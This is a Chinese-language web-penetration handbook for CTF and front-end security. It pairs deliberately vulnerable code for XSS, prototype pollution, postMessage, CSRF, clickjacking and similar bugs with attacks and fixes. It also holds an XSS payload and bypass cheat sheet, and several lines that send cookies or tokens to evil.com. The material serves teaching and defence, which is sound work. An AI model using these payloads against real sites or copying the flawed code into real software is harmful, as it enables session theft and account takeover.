# JS 渗透实战手册

> **v2 · 2026-11-28** ｜ 第 3 章已扩写：12 个漏洞每个都有「原理 + 有漏洞的代码 + 怎么打 + 修复」
> 如果你看到的是 v1（第 3 章只有一张表），说明打开的是旧缓存 —— 按 **Ctrl+F5** 刷新，或关掉重新打开文件。

> 面向 CTF Web 与真实前端漏洞。顺序：语言层 → 浏览器层 → 漏洞清单 → 速查表 → 防御。
> 每个漏洞按 原理 → 代码 → 危害 → 修复 四段写。

## 0. 怎么用

- 第 1 章：JS 语言里哪些特性会变成漏洞
- 第 2 章：浏览器层，DOM / 存储 / 通信，XSS 的主战场
- 第 3 章：漏洞清单，对着代码找
- 第 4 章：速查表与 payload 字典，打靶时翻
- 第 5 章：防御 checklist，写报告用

---

# 第 1 章 语言层：会变成漏洞的 JS 特性

## 1.1 动态类型与弱比较

**原理**：`==` 先转类型再比较，规则反直觉。

```js
"0" == false        // true
[] == 0             // true
[] == ""            // true
null == undefined   // true
null == 0           // false
NaN == NaN          // false
"1e3" == 1000       // true
```

**危害**：前端鉴权、校验被绕过。

```js
if (user.role == "admin") { showAdminPanel(); }
if (code == 0) { grantAccess(); }
```

**修复**：一律 `===`；校验用白名单 `["admin","user"].includes(role)`；前端校验永远不可信，服务端必须重做。

---

## 1.2 隐式转换与字符串拼接

```js
"1" + 1        // "11"   不是 2
1 + true       // 2
[] + {}        // "[object Object]"
```

**危害**：拼接 SQL / 命令 / 路径时注入。

```js
var sql = "SELECT * FROM users WHERE name='" + name + "'";
// name = ' OR '1'='1
```

**修复**：参数化查询；用 `execFile` 而不是 `exec`；路径先 `path.resolve` 再校验前缀。

---

## 1.3 原型与原型链（复习）

- **读**属性：自己 → `__proto__` → … → `null`
- **写**属性：只写自己

```js
function A() {}
var a = new A();
a.__proto__ === A.prototype                 // true
A.prototype.__proto__ === Object.prototype // true
Object.prototype.__proto__ === null        // true
```

只要能让**原型对象**被写入，所有对象就都多出这个属性。

---

## 1.4 原型链污染（Prototype Pollution）

**原理**：合并函数用 `for...in` 递归拷贝，遇到 `__proto__` 这个 key 时，赋值目标变成原型。

```js
function merge(target, source) {
  for (var key in source) {
    if (typeof source[key] === "object") {
      target[key] = merge(target[key] || {}, source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

merge({}, JSON.parse('{"__proto__":{"isAdmin":true}}'));
({}).isAdmin;   // true  ← 所有对象都被污染
```

**关键点**：`JSON.parse` 会把 `__proto__` 当普通 key 保留（对象字面量不会），所以 **JSON 输入是最常见入口**。

**客户端危害**：绕过 `if (user.isAdmin)`；触发 gadget（库读 `obj.innerHTML` / `obj.src` 时被污染成攻击者值）→ XSS。

**Node 端危害（更严重）**：污染 `Object.prototype` 后配合 `child_process` gadget 可达 RCE。

**检测**：`({}).polluted` 为 `undefined` 才安全。

**修复**：

- 合并时跳过 `__proto__` / `constructor` / `prototype`
- 用 `Object.create(null)` 做容器
- `JSON.parse(str, (k,v) => k === "__proto__" ? undefined : v)`
- 不可信 key 用 `Map` 存
- `Object.freeze(Object.prototype)`（治标）

---

## 1.5 this 与箭头函数

```js
var obj = {
  isAdmin: false,
  check: function () { return this.isAdmin; }
};
var f = obj.check;
f();          // undefined —— this 变成 window
```

**危害**：方法当回调传出去，`this` 丢失，鉴权判断读错对象。

**修复**：`bind`、箭头函数，或干脆不依赖 `this`。

---

## 1.6 闭包

**安全含义**：

- 状态藏在闭包里，全局搜不到，审计容易漏
- 每个闭包一份独立状态，可绕过“全局标志位”式的检查

```js
var check = (function () {
  var used = false;          // 外部看不到
  return function () {
    if (used) return false;
    used = true;
    return true;
  };
})();
```

---

## 1.7 事件循环与时序漏洞

**原理**：同步 → 微任务（Promise）→ 宏任务（setTimeout）。

**危害**：TOCTOU（检查与使用之间有时间差）。

```js
if (!state.used) {
  setTimeout(function () { doTransfer(); }, 0);  // 这期间 state 可能已被改
}
state.used = true;
```

**典型**：优惠券/验证码并发重复使用；“点击后禁用按钮”可被脚本绕过（禁用只是 UI）。

**修复**：服务端原子操作（唯一索引、乐观锁），前端禁用只当体验。

---

## 1.8 JSON 与 eval

```js
eval('{"a":1}')                  // 语法错误
eval('(' + '{"a":1}' + ')')      // 能跑，但危险
JSON.parse('{"a":1}')            // 正确
```

**危害**：任何拼进 `eval` 的输入 = 任意代码执行。

```js
var data = eval("(" + location.hash.slice(1) + ")");
```

**同类 sink**：`new Function(str)`、`setTimeout("code", 0)`、`setInterval("code", 0)`。

**修复**：`JSON.parse`；确需执行代码用沙箱或 Worker 隔离。

---

## 1.9 正则与 ReDoS

```js
/^(a+)+$/.test("aaaaaaaaaaaaaaaaaaaaaaaaaaaaX")   // 卡死
```

**危害**：一个请求打满 CPU → 拒绝服务。

**修复**：避免 `(a+)+`、`(a|a)*` 这类嵌套量词；限制输入长度；换 RE2 或加超时；别把用户输入直接拼进正则（还能注入正则语法）。

---

## 1.10 第三方脚本与供应链

```html
<script src="https://cdn.example.com/lib.js"></script>
```

没有 `integrity` 校验，CDN 被劫持或包被投毒 = 全站被控，等同存储型 XSS。

**修复**：SRI（`integrity="sha384-..."`）、自托管关键脚本、锁版本、审计 `postinstall` 脚本、CSP 限制 `script-src`。

---

# 第 2 章 浏览器层：source、sink 与上下文

## 2.1 source（输入从哪来）

| source                            | 说明           | 场景        |
| --------------------------------- | ------------ | --------- |
| `location.search`                 | `?q=xxx`     | 反射型       |
| `location.hash`                   | `#xxx`，不发服务器 | DOM 型     |
| `location.href`                   | 完整地址         | 跳转判断      |
| `document.referrer`               | 来源页          | 统计、返回     |
| `document.cookie`                 | cookie 内容    | 二次注入      |
| `localStorage` / `sessionStorage` | 本地存储         | SPA token |
| `window.name`                     | 跨页保留         | 少见但可用     |
| `postMessage` 的 `event.data`      | 跨窗口消息        | iframe 通信 |
| 表单输入 `.value`                     | 用户输入         | 存储型       |
| 服务端返回的 JSON                       | 前端渲染         | 存储型       |

## 2.2 sink（输入被当代码执行的地方）

| sink                             | 危险度 | 说明                  |
| -------------------------------- | --- | ------------------- |
| `innerHTML`                      | 高   | 解析 HTML             |
| `outerHTML`                      | 高   | 连自身标签一起换            |
| `insertAdjacentHTML`             | 高   | 插入 HTML 片段          |
| `document.write`                 | 高   | 写入文档流               |
| `eval` / `new Function`          | 极高  | 直接执行 JS             |
| `setTimeout("str")`              | 极高  | 字符串当代码              |
| `href = "javascript:..."`        | 高   | 伪协议                 |
| `setAttribute("onclick", str)`   | 高   | 事件处理器               |
| jQuery `.html() / .append()`     | 高   | 内部走 innerHTML       |
| `location = userInput`           | 中   | 开放重定向 / javascript: |
| `Range.createContextualFragment` | 高   | 解析 HTML             |
| `iframe srcdoc`                  | 高   | 内联 HTML             |

安全替代：`textContent`、`innerText`、`JSON.parse`。

## 2.3 上下文：决定 payload 长什么样

| #   | 上下文          | 例子                   | 破法                                |
| --- | ------------ | -------------------- | --------------------------------- |
| 1   | 标签之间         | `<div>输入</div>`      | `<img src=x onerror=alert(1)>`    |
| 2   | 双引号属性内       | `<input value="输入">` | `"><img src=x onerror=alert(1)>`  |
| 3   | 单引号属性内       | `<input value='输入'>` | `'><img src=x onerror=alert(1)>`  |
| 4   | 无引号属性        | `<input value=输入>`   | `x onmouseover=alert(1)`          |
| 5   | href/src     | `<a href="输入">`      | `javascript:alert(1)`             |
| 6   | script 字符串内  | `var a="输入"`         | `";alert(1);//`                   |
| 7   | script 模板字面量 | 反引号包裹的字符串            | ${alert(1)}                       |
| 8   | 注释内          | `<!-- 输入 -->`        | `--><img src=x onerror=alert(1)>` |
| 9   | 事件处理器内       | `onclick="输入"`       | `alert(1)` 或 `');alert(1);//`     |
| 10  | CSS 内        | `style="color:输入"`   | 老 IE 的 `expression()`，现代基本无解      |

先判断上下文，再选 payload。打不进去九成是上下文没对上。

## 2.4 Cookie 与 Web Storage

| 属性                | 作用       | 安全意义            |
| ----------------- | -------- | --------------- |
| `Path`            | 生效路径     | 限制泄露范围          |
| `Domain`          | 生效域名     | 子域共享，越大越危险      |
| `Expires/Max-Age` | 过期时间     | 不写 = 会话级        |
| `Secure`          | 只走 HTTPS | 防明文窃听           |
| `HttpOnly`        | JS 读不到   | 防 XSS 偷 session |
| `SameSite`        | 跨站是否携带   | 防 CSRF          |

关键结论：

- XSS 偷不到 HttpOnly 的 cookie
- `localStorage` 没有 HttpOnly，XSS 一定能读 → SPA 把 token 放这里风险更高
- CTF 的 flag 常放在非 HttpOnly 的 cookie 里

```js
document.cookie;                               // "a=1; b=2"
document.cookie.match(/flag=([^;]+)/)[1];      // 取值

document.cookie = "a=1";
document.cookie = "b=2";                       // 追加 → "a=1; b=2"，不是覆盖
document.cookie = "a=; max-age=0";             // 删除
```

## 2.5 postMessage 滥用

```js
// 危险：不校验 origin
window.addEventListener("message", function (e) {
  document.getElementById("msg").innerHTML = e.data;
});
```

攻击者在自己页面里内嵌目标站，然后：

```js
frames[0].postMessage("<img src=x onerror=alert(document.domain)>", "*");
```

**修复**：

```js
window.addEventListener("message", function (e) {
  if (e.origin !== "https://trusted.com") return;
  el.textContent = String(e.data);
});
```

**审计**：搜 `addEventListener("message"`，看有没有 `e.origin` 判断、`e.data` 有没有进 sink。

## 2.6 DOM Clobbering

**原理**：元素的 `id` / `name` 会自动变成全局变量，可覆盖脚本依赖的全局对象。

```html
<form id="config">
  <input name="url" value="javascript:alert(1)">
</form>
```

脚本读 `window.config.url` 时，读到的其实是这个 input。

**危害**：逻辑绕过，或把攻击者控制的值送进 sink。

**修复**：不依赖全局变量取配置，用 `document.getElementById` + 命名空间。

## 2.7 客户端鉴权不可信

```js
if (localStorage.getItem("role") === "admin") { showAdmin(); }  // 只改了 UI
```

前端代码全在用户机器上，“隐藏按钮”“拦截跳转”都能绕过。每个敏感操作服务端重新鉴权。

---

# 第 3 章 漏洞清单

> 每个漏洞四段：**原理**（为什么会发生）→ **有漏洞的代码** → **怎么打** → **危害与修复**。
> 先看汇总表定位，再翻到对应小节看原理。

## 3.0 汇总表

| 漏洞             | 一句话原理                    | 危害              | 修复关键词                 |
| -------------- | ------------------------ | --------------- | --------------------- |
| 反射型 XSS        | 参数原样拼进 HTML 返回           | 窃 cookie、钓鱼     | 输出编码                  |
| 存储型 XSS        | 输入存库后又被拼回 HTML           | 影响所有访问者         | 输出编码 + 富文本清洗          |
| DOM 型 XSS      | 前端把 source 塞进 sink       | 服务器无日志          | textContent           |
| 原型链污染          | 合并函数写进了 `__proto__`      | 权限绕过、Node RCE   | 跳过危险 key              |
| DOM Clobbering | id/name 覆盖全局变量           | 逻辑绕过、XSS        | 不用全局变量                |
| postMessage 滥用 | 不校验 origin 就渲染 e.data    | 跨站 XSS          | 校验 origin             |
| 开放重定向          | 跳转目标来自参数                 | 钓鱼、偷 OAuth code | 域名白名单                 |
| 点击劫持           | iframe 透明覆盖真按钮           | 诱导点击            | X-Frame-Options       |
| CSRF           | 浏览器自动带 cookie            | 以用户身份操作         | CSRF token + SameSite |
| 敏感信息前端存储       | localStorage 没有 HttpOnly | XSS 后直读         | HttpOnly cookie       |
| ReDoS          | 嵌套量词正则回溯爆炸               | DoS             | 限长、换 RE2              |
| 供应链投毒          | 第三方脚本无 SRI               | 全站沦陷            | SRI + 锁版本             |

---

## 3.1 反射型 XSS

**原理**：服务端把请求参数**原样拼进 HTML**，浏览器把它当标签解析。
漏洞点在**服务端拼接**这一步，浏览器只是照着执行。

**有漏洞的代码**

```php
<?php
$q = $_GET["q"];
echo "<h1>搜索结果：" . $q . "</h1>";
?>
```

**怎么打**

```text
/search.php?q=<img src=x onerror=alert(document.cookie)>
```

浏览器实际收到的 HTML：

```html
<h1>搜索结果：<img src=x onerror=alert(document.cookie)></h1>
```

`src=x` 加载失败 → 触发 `onerror` → 执行 JS。

**为什么能成**：`< >` 没被转义，浏览器无法区分“这是数据”还是“这是标签”。

**危害**：诱导受害者点链接，在目标域里执行任意 JS。

**修复**

```php
echo "<h1>搜索结果：" . htmlspecialchars($q, ENT_QUOTES, "UTF-8") . "</h1>";
```

---

## 3.2 存储型 XSS

**原理**：输入先存进数据库，**渲染页面时又被拼回 HTML**。和反射型的差别只是：payload 存在服务端，不用骗人点链接。

**有漏洞的代码**

```php
// 写入（不过滤）
$db->exec("INSERT INTO msg(content) VALUES('$content')");

// 渲染
while ($row = $res->fetch()) {
    echo "<div class='msg'>" . $row["content"] . "</div>";
}
```

**怎么打**：留言内容填

```html
<script>new Image().src="//evil.com/?c="+document.cookie</script>
```

**结果**：每个打开留言板的人都会自动把 cookie 发到攻击者服务器。

**为什么比反射型危险**：不用社工，打开页面就中；还能写成自传播蠕虫（发一条留言 → 读取访客好友列表 → 继续发）。

**修复**

- 渲染时编码（不是入库时过滤）
- 富文本先过 DOMPurify 再入库
- cookie 加 HttpOnly

---

## 3.3 DOM 型 XSS

**原理**：服务端**完全不参与**。前端 JS 自己把 `location.hash` 之类送进 `innerHTML`。

**有漏洞的代码**

```js
var kw = decodeURIComponent(location.hash.slice(1));
document.getElementById("result").innerHTML = "你搜索的是：" + kw;
```

**怎么打**

```text
page.html#<img src=x onerror=alert(1)>
```

**为什么难发现**：`#` 后面的内容**不发给服务器**，服务器日志和 WAF 都看不到 payload。

**验证方法**：F12 里手改 `location.hash`，看页面会不会重新渲染。

**修复**

```js
document.getElementById("result").textContent = "你搜索的是：" + kw;
```

---

## 3.4 原型链污染

**原理**：合并函数递归拷贝时，如果 key 是 `__proto__`，`target["__proto__"] = {...}` **不是新增属性，而是改掉原型** → 所有对象都继承。

**有漏洞的代码**

```js
function merge(target, source) {
  for (var key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      target[key] = merge(target[key] || {}, source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
// 接口：POST /api/settings  body 直接 merge 进用户配置
merge(userConfig, JSON.parse(req.body));
```

**怎么打**

```json
{"__proto__":{"isAdmin":true}}
```

**结果**

```js
({}).isAdmin            // true
userConfig.isAdmin      // true  ← 前端鉴权直接通过

if (user.isAdmin) { showAdminPanel(); }   // 被绕过
```

**为什么 `JSON.parse` 是关键**：对象字面量里的 `__proto__` 会改原型，不会成为 key；但 `JSON.parse` 会把它当**普通字符串 key** 保留下来，所以 JSON 接口是最大入口。

**危害升级（Node）**：污染 `Object.prototype` 后，往 `child_process` 传参的库会读到被污染的 `shell` / `env` / `NODE_OPTIONS` → 任意命令执行。这条链在 CTF 里出现频率很高。

**修复**

```js
const BLOCK = new Set(["__proto__", "constructor", "prototype"]);
for (const k of Object.keys(source)) {
  if (BLOCK.has(k)) continue;
  ...
}
// 或者：const target = Object.create(null);
```

---

## 3.5 DOM Clobbering

**原理**：HTML 里的 `id` / `name` 会自动变成 `window` 的属性；写成 `<form id=x><input name=y>` 时，`window.x.y` 就指向那个 input。

**有漏洞的代码**

```js
var cfg = window.config || {};       // 以为读的是配置对象
document.getElementById("link").href = cfg.url || "#";
```

**怎么打**：在能插入 HTML 的地方（富文本、留言）塞

```html
<form id="config"><input name="url" value="javascript:alert(1)"></form>
```

**结果**：点那个链接就执行 JS。脚本没写错，是它读到的“配置”被 DOM 顶替了。

**为什么叫 clobber**：clobber = 覆盖。攻击者没执行任何 JS，只是**用 DOM 结构覆盖了 JS 的变量**。

**修复**

```js
var el = document.getElementById("site-config");   // 明确取值，不靠全局
var url = el ? el.dataset.url : "#";
```

---

## 3.6 postMessage 滥用

**原理**：`message` 事件可以来自**任意窗口**。不校验 `origin`，等于把 `innerHTML` 的写权限开放给全网。

**有漏洞的代码**

```js
window.addEventListener("message", function (e) {
  document.getElementById("msg").innerHTML = e.data;   // 没校验 e.origin
});
```

**怎么打**：攻击者在自己页面里内嵌目标站，再发消息

```js
var w = window.open("https://target.com/widget");
setTimeout(function () {
  w.postMessage("<img src=x onerror=alert(document.domain)>", "*");
}, 2000);
```

**危害**：任何网站都能在目标域里执行 JS，危害等同存储型 XSS。

**修复**

```js
window.addEventListener("message", function (e) {
  if (e.origin !== "https://trusted.com") return;      // 白名单
  document.getElementById("msg").textContent = String(e.data);
});
```

---

## 3.7 开放重定向

**原理**：跳转目标来自参数且不校验，攻击者可以让“可信域名”跳到自己的站点。

**有漏洞的代码**

```js
app.get("/jump", function (req, res) {
  res.redirect(req.query.next);       // 用户控制目标
});
```

**怎么打**

```text
https://target.com/jump?next=https://evil.com/login
https://target.com/jump?next=//evil.com/login       （协议相对，绕过 https:// 检查）
https://target.com/jump?next=/\evil.com             （反斜杠，浏览器会当 //）
https://target.com/jump?next=https:evil.com          （少一个斜杠也成立）
```

**危害**：链接开头是 target.com，受害者容易信；常用来偷 OAuth 的 `code`（把 redirect_uri 指到攻击者站）。

**修复**

```js
if (!/^\/(?!\/)/.test(next)) return res.redirect("/");   // 只允许单斜杠开头的站内路径
```

---

## 3.8 点击劫持

**原理**：把目标站用 `iframe` 套在攻击者页面上，调成透明并精确覆盖在一个诱饵按钮上。用户点的是**真按钮**，只是看不见。

**攻击页面**

```html
<style>
  iframe { position:absolute; top:0; left:0; width:100%; height:100%;
           opacity:0.0001; z-index:2; }
  .bait  { position:absolute; top:300px; left:400px; z-index:1; }
</style>
<div class="bait">点击领取奖励</div>
<iframe src="https://target.com/settings/delete"></iframe>
```

**危害**：用户在自己已登录的站点上完成了删除/转账/授权操作。

**为什么 JS 防不住**：常见的 frame busting（`if (top != self) top.location = self.location`）可以被 `sandbox` 属性或禁止脚本的 iframe 绕过。

**修复**

```text
X-Frame-Options: DENY
Content-Security-Policy: frame-ancestors 'none'
```

---

## 3.9 CSRF

**原理**：浏览器发请求时会**自动带上目标域的 cookie**。攻击者站点不需要读到响应，只要让浏览器把请求发出去就赢了。

**有漏洞的代码**（只有 cookie 鉴权，没有 token）

```js
app.post("/transfer", function (req, res) {
  var u = getUserByCookie(req);              // 只认 cookie
  transfer(u, req.body.to, req.body.amount);
});
```

**攻击页面**（受害者访问即触发）

```html
<form action="https://bank.com/transfer" method="POST" id="f">
  <input name="to" value="attacker">
  <input name="amount" value="10000">
</form>
<script>document.getElementById("f").submit();</script>
```

**为什么 SameSite=Lax 能挡大部分**：跨站的 POST 请求不会带 cookie，表单提交就失效了。

**修复**

- 每个表单带随机 CSRF token，服务端校验
- cookie 设 `SameSite=Lax` 或 `Strict`
- 敏感操作校验 `Origin` / `Referer`

---

## 3.10 敏感信息前端存储

**原理**：`localStorage` **没有 HttpOnly** 这种保护，同源下任何 JS 都能读。

**有漏洞的代码**

```js
localStorage.setItem("token", jwt);        // 登录后存这里
fetch("/api/me", { headers: { Authorization: "Bearer " + localStorage.token } });
```

**怎么打**：只要站点有任意一处 XSS，一行就够了

```js
fetch("//evil.com/?t=" + localStorage.token);
```

**对比**

| 存储位置            | XSS 能读吗 |
| --------------- | ------- |
| `localStorage`  | 能       |
| 普通 cookie       | 能       |
| HttpOnly cookie | 不能      |

**修复**：session 放 HttpOnly cookie；必须放前端时用短期 token + 刷新机制。

---

## 3.11 ReDoS

**原理**：回溯型正则遇到“嵌套量词 + 大量重复字符 + 一个不匹配的尾巴”，会尝试指数级的组合。

**有漏洞的代码**

```js
var re = /^(a+)+$/;
if (re.test(req.body.name)) { ... }     // name 由用户控制
```

**怎么打**

```text
name = aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!
```

30 个 a 就可能让单核跑满几十秒；再长直接卡死进程。

**危害**：一个请求打垮服务，不需要带宽。

**修复**

- 改写正则，去掉嵌套量词（`^a+$` 就够了）
- 限制输入长度
- 用 RE2 这类无回溯引擎，或加执行超时

---

## 3.12 供应链投毒

**原理**：页面引用第三方脚本，浏览器**无条件信任它**。CDN 被劫持、npm 包被投毒、维护者账号被盗，都等于攻击者拿到了全站 JS 执行权。

**有漏洞的代码**

```html
<script src="https://cdn.example.com/lib@latest/lib.js"></script>
```

**怎么打**（攻击者视角）

- 抢注相似包名（typosquatting）
- 给热门包提 PR 加一行 `fetch("//evil/?c="+document.cookie)`
- 劫持 CDN 或 DNS

**危害**：不用找 XSS，直接在所有用户浏览器里执行代码，等同存储型 XSS 且更隐蔽。

**修复**

```html
<script src="/static/lib.js"
        integrity="sha384-xxxx"
        crossorigin="anonymous"></script>
```

加上：锁版本、审计 `postinstall`、CSP 限制 `script-src`。

---

## 3.13 XSS 三类对比

| 类型    | 入口                | 是否存储     | 触发方式       |
| ----- | ----------------- | -------- | ---------- |
| 反射型   | URL 参数            | 否        | 受害者点链接     |
| 存储型   | 表单/留言/资料          | 是        | 任何人访问该页    |
| DOM 型 | `location.hash` 等 | 否（在浏览器里） | 前端 JS 自己渲染 |

## 3.14 XSS 危害链

1. 偷非 HttpOnly cookie → 接管会话
2. 代替用户操作（转账、改密、加管理员）
3. 键盘记录、表单劫持
4. 页面内钓鱼（假登录框）
5. 内网探测（拿浏览器当跳板）
6. 先偷 CSRF token 再串联攻击

---

# 第 4 章 速查表与字典

## 4.1 payload 按上下文

**标签之间（无过滤）**

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<iframe src=javascript:alert(1)>
```

注意：经 `innerHTML` 插入时 `<script>` 不执行，优先事件型标签。

**属性内（双引号）**

```html
"><img src=x onerror=alert(1)>
"><svg onload=alert(1)>
" autofocus onfocus="alert(1)
" onmouseover="alert(1)
```

**属性内（单引号）**

```html
'><img src=x onerror=alert(1)>
' autofocus onfocus='alert(1)
```

**href / src**

```html
javascript:alert(1)
javascript:alert(document.domain)
data:text/html,<script>alert(1)</script>
```

**script 字符串内**

```js
";alert(1);//
';alert(1);//
</script><img src=x onerror=alert(1)>
```

**模板字面量内**

```js
${alert(1)}
${alert(document.domain)}
```

**注释内**

```html
--><img src=x onerror=alert(1)>
```

**事件处理器内**

```html
alert(1)
');alert(1);//
"));alert(1);//
```

**变形（不带括号/关键字）**

```html
<img src=x onerror=alert`1`>
<img src=x onerror=top["al"+"ert"](1)>
<img src=x onerror=window["ale"+"rt"](1)>
<svg onload=confirm(1)>
<svg onload=prompt(1)>
```

## 4.2 常用事件处理器

| 事件                      | 触发条件                  |
| ----------------------- | --------------------- |
| `onerror`               | 资源加载失败                |
| `onload`                | 加载完成（svg/body/iframe） |
| `onfocus` + `autofocus` | 自动获得焦点                |
| `onmouseover`           | 鼠标移入                  |
| `onclick`               | 点击                    |
| `ontoggle`              | `<details open>` 展开   |
| `onanimationstart`      | CSS 动画开始              |
| `onstart`               | `<marquee>` 开始滚动      |

## 4.3 编码表

**HTML 实体**

| 字符  | 实体                          |
| --- | --------------------------- |
| `<` | `&lt;` / `&#60;` / `&#x3c;` |
| `>` | `&gt;`                      |
| `"` | `&quot;` / `&#34;`          |
| `'` | `&#39;` / `&apos;`          |
| `(` | `&#40;`                     |
| `)` | `&#41;`                     |

**URL 编码**

| 字符  | 编码          |
| --- | ----------- |
| `<` | `%3C`       |
| `>` | `%3E`       |
| `"` | `%22`       |
| `'` | `%27`       |
| 空格  | `%20` 或 `+` |
| `#` | `%23`       |

**JS 转义**

| 形式      | 例子           |
| ------- | ------------ |
| Unicode | `\u0061` = a |
| 十六进制    | `\x61` = a   |
| 八进制     | `\141` = a   |

**Base64**：`alert(1)` → `YWxlcnQoMSk=`

## 4.4 常见绕过

| 过滤了什么      | 绕过思路                                          |
| ---------- | --------------------------------------------- |
| `<script>` | 换 `<img onerror>`、`<svg onload>`              |
| 关键字 alert  | `top["al"+"ert"](1)`、`confirm(1)`、`prompt(1)` |
| 括号         | `alert(1)` 写成标签模板形式                           |
| 空格         | `<img/src=x/onerror=alert(1)>`                |
| 大小写过滤      | `<ImG sRc=x OnErRoR=alert(1)>`                |
| 单次替换       | 双写：`<scr<script>ipt>`                         |
| 引号被转义      | 无引号属性 + 事件                                    |
| 长度限制       | 外链 `<script src=//x.ja/1>`                    |
| 只过滤小写      | 大小写混写 + HTML 实体                               |

## 4.5 审计 grep 关键字

```text
innerHTML        outerHTML        insertAdjacentHTML
document.write   eval(            new Function(
setTimeout(      setInterval(     srcdoc
postMessage      addEventListener("message"
location.search  location.hash    location.href
document.referrer                 localStorage
dangerouslySetInnerHTML           v-html
.html(           .append(         .after(
```

后端/模板：

```text
<?=              <?php echo       {!! !!}
|safe            mark_safe        autoescape off
render_template_string
```

## 4.6 拿到反射点的 10 步

1. 输入随机串 `zzq123`，确认原样出现在响应里
2. 判断落在哪个上下文（标签之间 / 属性 / script / 注释）
3. 输入 `<>"'` 四字符，看谁被转义、谁被删
4. 区分“编码”（能还原）还是“过滤”（直接删）
5. 按上下文写最小 payload
6. 不弹就 F12 看真实生成的 HTML，对比你以为的
7. 试事件型标签，绕 `<script>` 限制
8. 试编码绕过（HTML 实体 / URL / Unicode）
9. 用 `alert(document.domain)` 证明影响面
10. 记录 URL、payload、上下文、绕过手法

## 4.7 工具

| 工具                | 用途                                    |
| ----------------- | ------------------------------------- |
| Burp Suite        | 拦截改包、Repeater 反复试                     |
| F12               | 看生成的 HTML、Console、Application→Cookies |
| XSStrike / dalfox | 自动扫（先手打，别依赖）                          |
| CyberChef         | 编码转换                                  |
| HackBar           | 快速改 URL 参数                            |

---

# 第 5 章 防御 checklist

**输出编码**

- HTML 上下文：`& < > " '` 全实体化
- 属性上下文：加引号 + 实体化
- JS 上下文：`JSON.stringify` 后转义 `< / > &`
- URL 上下文：`encodeURIComponent`

**输入处理**

- 白名单优先于黑名单
- 富文本用 DOMPurify 之类成熟库
- 限制长度

**浏览器侧**

- `Content-Security-Policy: default-src 'self'; script-src 'self'`
- cookie 加 `HttpOnly` + `Secure` + `SameSite=Lax`
- `X-Frame-Options: DENY` 或 CSP `frame-ancestors 'none'`
- `X-Content-Type-Options: nosniff`

**代码层**

- 禁用 `eval` / `new Function` / 字符串版 setTimeout
- DOM 操作优先 `textContent`
- 合并函数过滤 `__proto__`
- `postMessage` 校验 `origin`
- 第三方脚本加 SRI

**服务端**

- 所有鉴权服务端做
- 参数化查询
- 敏感操作二次确认 + CSRF token

---

以下是可能导致 DOM-XSS 漏洞的一些主要汇：

`document.write() document.writeln() document.domain element.innerHTML element.outerHTML element.insertAdjacentHTML element.onevent`

以下 jQuery 函数也是可能导致 DOM-XSS 漏洞的汇源：

`add() after() append() animate() insertAfter() insertBefore() before() html() prepend() replaceAll() replaceWith() wrap() wrapInner() wrapAll() has() constructor() init() index() jQuery.parseHTML() \$.parseHTML()`

# 附录 一页速记

```text
XSS = source → 上下文 → sink
source：?q  #hash  referrer  cookie  postMessage  表单
sink  ：innerHTML  document.write  eval  href=javascript:
上下文决定 payload：标签之间 / 属性内 / script 内 / 注释内 / href
innerHTML 塞的 <script> 不执行 → 用 onerror / onload
偷 cookie 前提：非 HttpOnly
原型污染入口：JSON.parse + 递归 merge
看到 location 三件套 → 顺着找 sink 就是 XSS 路径
```

---

*配套靶场：xss.html（L1 标签之间 → L2 属性内 → L3 hash → L4 存储型）。*
